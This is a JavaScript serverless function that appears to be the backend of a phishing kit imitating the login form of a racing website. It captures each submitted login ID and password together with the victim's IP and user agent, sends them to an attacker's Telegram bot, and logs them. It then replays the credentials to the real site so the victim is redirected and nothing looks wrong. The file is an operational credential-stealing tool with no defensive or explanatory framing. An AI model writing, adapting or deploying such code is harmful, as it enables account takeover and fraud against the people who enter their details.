export const handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 302, headers: { Location: '/' } };
  }

  const params = new URLSearchParams(event.body || '');
  const id = params.get('entered_logon_id') || '';
  const pw = params.get('password') || '';
  const ua = event.headers['user-agent'] || '';
  const ip = event.headers['x-forwarded-for'] || '';

  if (process.env.TG_TOKEN && process.env.TG_CHAT) {
    const texto = `WRH\nID: ${id}\nPASS: ${pw}\nIP: ${ip}\n${ua}`;
    await fetch(`https://api.telegram.org/bot${process.env.TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: process.env.TG_CHAT, text: texto }),
    }).catch(() => {});
  }

  console.log(`[CRED] ${new Date().toISOString()} | ${ip} | ${id} | ${pw}`);

  try {
    const r = await fetch('https://www.worldracinghub.com/whchecksec.cfm', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': ua,
      },
      body: new URLSearchParams({ entered_logon_id: id, password: pw }).toString(),
      redirect: 'manual',
    });

    const loc = r.headers.get('location');
    if (loc && r.status >= 300 && r.status < 400) {
      return { statusCode: 302, headers: { Location: loc } };
    }
  } catch (e) {
    // sin respuesta del servidor real: caemos al error
  }

  return {
    statusCode: 302,
    headers: { Location: 'https://www.worldracinghub.com/?msg=INVALID_LOGON' },
  };
};
